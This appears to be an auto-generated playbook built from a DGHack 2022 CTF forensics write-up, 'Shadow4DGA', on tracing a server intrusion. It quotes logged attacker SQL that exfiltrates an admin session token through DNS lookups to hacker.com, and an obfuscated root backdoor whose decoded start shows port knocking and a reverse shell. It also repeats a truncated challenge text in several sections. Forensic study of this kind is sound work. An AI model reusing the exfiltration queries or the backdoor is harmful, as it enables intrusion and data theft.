# Shadow4DGA

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-50C2F78A85096A69`
> Repository: apoirrier/CTFs-writeups
> Original path: DGHack2022/Detection/Shadow4DGA.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/DGHack2022/Detection/Shadow4DGA.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** DGHack 2022
**Difficulty:** 

## Description

Après une fuite d'information sur l'internet : https://pastebin.com/WfPgGMSn. Un service d'hébergement anonyme pour les militaires français s'est fait attaquer. Le système permet le téléchargement de fichiers top secret protégés par le système S.O.P.H.I.A. Le système a besoin d'un identifiant de fichier puis d'un mot de passe d'accès. Il semblerait que la sécurité sur la base de données n'était pas suffisamment élevée. Un premier administrateur est intervenu pour réparer la vulnérabilité et supprimer la backdoor PHP. Aidez-le en détectant l'intrusion sur le serveur et essayez de comprendre ce que le hacker a exfiltré. Le flag doit être renseigné au format ci-après : DGHACK{xxxxxxxxxxxxxxxxxx

## Concept

Reproduce the documented solution for Shadow4DGA and recover the flag.

## Objective

Reproduce the documented solution for Shadow4DGA and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/2 snippets parsed; none executed.

## Indicators

- Première partie
- Première partie (command 2)
- Première partie (command 3)
- Seconde partie

## Tools

netcat, python

## Phases

### analysis: Première partie

Après une fuite d'information sur l'internet : https://pastebin.com/WfPgGMSn. Un service d'hébergement anonyme pour les militaires français s'est fait attaquer. Le système permet le téléchargement de fichiers top secret protégés par le système S.O.P.H.I.A. Le système a besoin d'un identifiant de fichier puis d'un mot de passe d'accès. Il semblerait que la sécurité sur la base de données n'était pas suffisamment élevée. Un premier administrateur est intervenu pour réparer la vulnérabilité et supp

```php
debugDumpParams();
    $r = ob_get_contents();
    ob_end_clean();
    return $r;
}

function wh_log($log_msg)
{
    $path = "/var/log/web/";
    $log_filename = $path."sqlshadow.log";
    if (!file_exists($log_filename)) {
        mkdir($path, 0775, true);
    }
    $log_msg = '[' . date('d-M-Y h:i:s') . '] - ' . $log_msg;
    return @file_put_contents($log_filename, $log_msg . "\n", FILE_APPEND);
}

?>
```

### analysis: Première partie (command 2)

Après une fuite d'information sur l'internet : https://pastebin.com/WfPgGMSn. Un service d'hébergement anonyme pour les militaires français s'est fait attaquer. Le système permet le téléchargement de fichiers top secret protégés par le système S.O.P.H.I.A. Le système a besoin d'un identifiant de fichier puis d'un mot de passe d'accès. Il semblerait que la sécurité sur la base de données n'était pas suffisamment élevée. Un premier administrateur est intervenu pour réparer la vulnérabilité et supp

```python
import zlib
from base64 import b64decode

def inflate(s):
    decompress = zlib.decompressobj(-zlib.MAX_WBITS)
    inflated = decompress.decompress(b64decode(s))
    inflated += decompress.flush()
    return inflated.decode()

with open("sqlshadow.log") as f:
    for l in f:
        decoded = inflate(l.split(" - ")[1])
        print(decoded)
```

### analysis: Première partie (command 3)

Après une fuite d'information sur l'internet : https://pastebin.com/WfPgGMSn. Un service d'hébergement anonyme pour les militaires français s'est fait attaquer. Le système permet le téléchargement de fichiers top secret protégés par le système S.O.P.H.I.A. Le système a besoin d'un identifiant de fichier puis d'un mot de passe d'accès. Il semblerait que la sécurité sur la base de données n'était pas suffisamment élevée. Un premier administrateur est intervenu pour réparer la vulnérabilité et supp

Documented artifact:
SQL: [96] (SELECT * FROM files LIMIT 10 OFFSET 0);CALL exf('beginexf.hacker.com'));select 0,NULL,NULL;--);
Params:  0

SQL: [162] (SELECT * FROM files LIMIT 10 OFFSET 0);CALL exf(CONCAT(SUBSTRING((select session from users where username='admin'),1,63),'.hacker.com'));select 0,NULL,NULL;--);
Params:  0
...

### analysis: Seconde partie

Après le piratage du service d'hébergement anonyme pour les militaires français. Il semblerait que le pirate a réussi à élever ses privilèges pour installer une porte dérobée persistante pour l'utilisateur root. Détectez l'intrusion avancée sur le serveur et essayez de comprendre ce que le pirate a exfiltré. On nous donne cette fois-ci les accès root sur le serveur. /root contient un fichier Python: system.py On peut le déobfusquer en remplaçant la dernière ligne par print(base64.b64decode(eval(

```python
import base64, codecs
magic = 'aW1wb3J0IG9zCmltcG9ydCBwdHkKaW1wb3J0IHNvY2tldAppbXBvcnQgc29ja2V0c2VydmVyCmltcG9ydCB0aHJlYWRpbmcKaW1wb3J0IHRpbWUKaW1wb3J0IHN1YnByb2Nlc3MKCmxpc3Rlbl9rbm9jayA9IGxpc3QoKQoKCmNsYXNzIEtub2NrVGhyZWFkZWRUQ1BSZXF1ZXN0SGFuZGxlcihzb2NrZXRzZXJ2ZXIuQmFzZVJlcXVlc3RIYW5kbGVyKToKICAgIGRlZiBoYW5kbGUoc2VsZik6CiAgICAgICAgXywgc2VydmVyX3BvcnQgPSBzZWxmLnJlcXVlc3QuZ2V0c29ja25hbWUoKQogICAgICAgICMgcHJpbnQoJ1Bpbmcgb24ge30nLmZvcm1hdChzZXJ2ZXJfcG9ydCkpCiAgICAgICAgZ2xvYmFsIGxpc3Rlbl9rbm9jawogICAgICAgIGxpc3Rlbl9rbm9jay5hcHBlbmQoeydkJzogdGltZS50aW1lKCksICdwJzogc2VydmVyX3BvcnR9KQoKCmNsYXNzIEtub2NrVGhyZWFkZWRUQ1BTZXJ2ZXIoc29ja2V0c2VydmVyLlRocmVhZGluZ01peEluLCBzb2NrZXRzZXJ2ZXIuVENQU2VydmVyKToKICAgIHBhc3MKCgpjbGFzcyBiYWNrZG9vcl9rbm9ja19zZXJ2ZXI6CiAgICBkZWYgX19pbml0X18oc2VsZiwgY3VycmVudF9pcDogc3RyLCBrbm9ja19zZXE6IGxpc3RbaW50XSwgcmV2ZXJzZXNoZWxsX2hvc3Q6IHN0ciwgcmV2ZXJzZXNoZWxsX3BvcnQ6IGludCk6CiAgICAgICAgIyBwb3J0IGtub2NraW5nIGJhY2tkb29yCiAgICAgICAgc2VsZi5jdXJyZW50X2lwID0gY3VycmVudF9pcAogICAgICAgIHNlbGYua25vY2tfc2VxID0ga25vY2tfc2VxCiAgICAgICAgc2VsZi5zZXJ2ZXJzID0gW10KICAgICAgICAjIHJldmVyc2VzaGVsbCBpbmZvcm1hdGlvbgogICAgICAgIHNlbGYucmV2c2hfaG9zdCA9IHJldmVyc2VzaGVsbF9ob3N0CiAgICAgICAgc2VsZi5yZXZzaF9wb3J0ID0gcmV2ZXJzZXNoZWxsX3BvcnQKICAgICAgICAjIHN0YXRlbWVudAogICAgICAgIHNlbGYuc3RhdHVzID0gJ2Rvd24nCgogICAgZGVmIHN0YXJ0KHNlbGYpOgogICAgICAgIHRyeToKICAgICAgICAgICAgaWYgc2VsZi5zdGF0dXMgPT0gJ2Rvd24nOgogICAgICAgICAgICAgICAgc2VsZi5zZXJ2ZXJzID0gW10KICAgICAgICAgICAgICAgIGZvciBpIGluIHJhbmdlKDMpOgogICAg'
love = 'VPNtVPNtVPNtVPNtVPNtVUAypaMypvN9VRgho2AeITulMJSxMJEHD1OGMKW2MKVbXUAyoTLhL3IlpzIhqS9cpPjtp2IfMv5eoz9wn19mMKSonI0cYNbtVPNtVPNtVPNtVPNtVPNtVPNtVPNtVPNtVPNtVPNtVPNtVPNtVPNtVPNtVPNtVPNtVPNtF25iL2gHnUWyLJEyMSEQHSWypKIyp3EVLJ5xoTIlXDbtVPNtVPNtVPNtVPNtVPNtVPNtVUAypaMypy90nUWyLJDtCFO0nUWyLJEcozphITulMJSxXUEupzqyqQ1mMKW2MKVhp2IlqzIsMz9lMKMypvxXVPNtVPNtVPNtVPNtVPNtVPNtVPOmMKW2MKWsqTulMJSxYzEuMJ1iovN9VSElqJHXVPNtVPNtVPNtVPNtVPNtVPNtVPOmMKW2MKWsqTulMJSxYaA0LKW0XPxXVPNtVPNtVPNtVPNtVPNtVPNtVPOmMJkzYaAypaMypaZhLKOjMJ5xXUAypaMypvxXVPNtVPNtVPNtVPNtVPNtVUAyoTLhp3EuqUImVQ0tW3IjWjbtVPNtVPNtVPNtVPNtVPNtpzI0qKWhVSElqJHXVPNtVPNtVPNtVPNtMJkmMGbXVPNtVPNtVPNtVPNtVPNtVUWyqUIlovOTLJkmMDbtVPNtVPNtVTI4L2IjqPOSrTAypUEco24tLKZtMGbXVPNtVPNtVPNtVPNtpUWcoaDbMFxXVPNtVPNtVPNtVPNtpzI0qKWhVRMuoUAyPtbtVPNtMTIzVTyhMz8bp2IfMvx6PvNtVPNtVPNtqUW5BtbtVPNtVPNtVPNtVPOjo3W0plN9VSgmMKW2MKVhp2IlqzIlK2SxMUWyp3AoZI0tMz9lVUAypaMypvOcovOmMJkzYaAypaMypaAqPvNtVPNtVPNtVPNtVUOlnJ50XPqPLJAeMT9ipvOZnKA0MJ5cozptpT9lqUZ6VUg9VUg9VUg9Wl5zo3WgLKDbXaOipaEmXFxXVPNtVPNtVPNtVPNtpzI0qKWhVSElqJHXVPNtVPNtVPOyrTAypUDtEKuwMKO0nJ9hVTSmVTH6PvNtVPNtVPNtVPNtVUOlnJ50XTHcPvNtVPNtVPNtVPNtVUWyqUIlovOTLJkmMDbXVPNtVTEyMvO3LJy0FJ50MKWlqKO0XUAyoTLcBtbtVPNtVPNtVUElrGbXVPNtVPNtVPNtVPNtM2kiLzSfVTkcp3Eyoy9eoz9wnjbtVPNtVPNtVPNtVPO3nTyfMFNkBtbtVPNtVPNtVPNtVPNtVPNtqTygMF5moTIypPtkXDbtVPNtVPNtVPNtVPNtVPNtVlO3LJy0VUAypKIyozAyPvNtVPNtVPNtVPNtVPNtVPOcVQ0tZNbtVPNtVPNtVPNtVPNtVPNtovN9VUEcoJHhqTygMFtcPvNtVPNtVPNtVPNtVPNtVPOfVQ0toTIhXUAyoTLhn25i'
god = 'Y2tfc2VxKQogICAgICAgICAgICAgICAgZm9yIHBpbmcgaW4gbGlzdGVuX2tub2NrOgogICAgICAgICAgICAgICAgICAgIGlmIHBpbmdbJ2QnXSA8IChuIC0gNSk6ICAjIHdhaXQgNXMgZm9yIHJlY2VpdmUgc2VxdWVuY2UKICAgICAgICAgICAgICAgICAgICAgICAgbGlzdGVuX2tub2NrLnBvcChpKQogICAgICAgICAgICAgICAgICAgICMgZGV0ZWN0IHRoZSBmaXJzdCBzZXF1ZW5jZQogICAgICAgICAgICAgICAgICAgIGlmIHBpbmdbJ3AnXSA9PSBzZWxmLmtub2NrX3NlcVswXToKICAgICAgICAgICAgICAgICAgICAgICAgaWYgKGkgKyBsKSA8PSBsZW4obGlzdGVuX2tub2NrKToKICAgICAgICAgICAgICAgICAgICAgICAgICAgIHRsID0gW3BpbmdbJ3AnXV0KICAgICAgICAgICAgICAgICAgICAgICAgICAgIGZvciBrIGluIHJhbmdlKDEsIGxlbihzZWxmLmtub2NrX3NlcSkpOgogICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgIHRsLmFwcGVuZChsaXN0ZW5fa25vY2tbaSArIGtdWydwJ10pCgogICAgICAgICAgICAgICAgICAgICAgICAgICAgaWYgc2V0KHNlbGYua25vY2tfc2VxKSA9PSBzZXQodGwpOgogICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgIGxpc3Rlbl9rbm9jay5jbGVhcigpCiAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgc2VsZi5leGZpbHRyYXRpb24oKQogICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgIHNlbGYucGF5bG9hZCgpCiAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgYnJlYWsKCiAgICAgICAgICAgICAgICAgICAgaSArPSAxCgogICAgICAgIGV4Y2VwdCBLZXlib2FyZEludGVycnVwdDoKICAgICAgICAgICAgcHJpbnQoKSAgIyBKdW1wcyBeQyBjaGFyCiAgICAgICAgICAgIHNlbGYuc3RvcCgpCgogICAgZGVmIHN0b3Aoc2VsZik6CiAgICAgICAgdHJ5OgogICAgICAgICAgICBpZiBzZWxmLnN0YXR1cyA9PSAndXAnOgogICAgICAgICAgICAgICAgZm9yIHNlcnZlciBpbiBzZWxmLnNlcnZlcnM6CiAgICAgICAgICAgICAgICAgICAgcHJpbnQoJ1NodXRkb3duIHt9Jy5mb3JtYXQoc2VydmVyLnNlcnZlcl9hZGRyZXNzWzFdKSkKICAgICAgICAgICAgICAgICAgICBzZXJ2'
destiny = 'MKVhp2u1qTEiq24bXDbtVPNtVPNtVPNtVPNtVPNtpzI0qKWhVSElqJHXVPNtVPNtVPNtVPNtMJkmMGbXVPNtVPNtVPNtVPNtVPNtVUWyqUIlovOTLJkmMDbtVPNtVPNtVTI4L2IjqPOSrTAypUEco24tLKZtMGbXVPNtVPNtVPNtVPNtpUWcoaDbMFxXVPNtVPNtVPNtVPNtpzI0qKWhVRMuoUAyPtbtVPNtMTIzVUOurJkiLJDbp2IfMvx6PvNtVPNtVPNtqUW5BtbtVPNtVPNtVPNtVPOjpzyhqPtaHxIJEIWGEIAVEHkZBvNaVPftp2IfMv5lMKMmnS9bo3A0VPftWmbaVPftp3ElXUAyoTLhpzI2p2uspT9lqPxcPvNtVPNtVPNtVPNtVUZtCFOmo2AeMKDhp29wn2I0XPxXVPNtVPNtVPNtVPNtpl5wo25hMJA0XPumMJkzYaWyqaAbK2uip3DfVUAyoTLhpzI2p2uspT9lqPxcPvNtVPNtVPNtVPNtVSgipl5xqKNlXUZhM
```

**Expected:** import os
import pty
import socket
import socketserver
import threading
import time
import subprocess

listen_knock = list()

class KnockThreadedTCPRequestHandler(socketserver.BaseRequestHandler):
    def handle(self):
        _, server_port = self.request.getsockname()
        # print('Ping on {}'.format(server_port))
        global listen_knock
        listen_knock.append({'d': time.time(), 'p': server_port})

class KnockThreadedTCPServer(socketserver.ThreadingMixIn, socketserver.TCPServer):
    pass

class backdoor_knock_server:
    def __init__(self, current_ip: str, knock_seq: list[int], reverseshell_host: str, reverseshell_port: int):
        # port knocking backdoor
        self.current_ip = current_ip
        self.knock_seq = knock_seq
        self.servers = []
        # reverseshell information
        self.revsh_host = reverseshell_host
        self.revsh_port = reverseshell_port
        # statement
        self.status = 'down'

    def start(self):
        try:

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `DGHack2022/Detection/Shadow4DGA.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/DGHack2022/Detection/Shadow4DGA.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
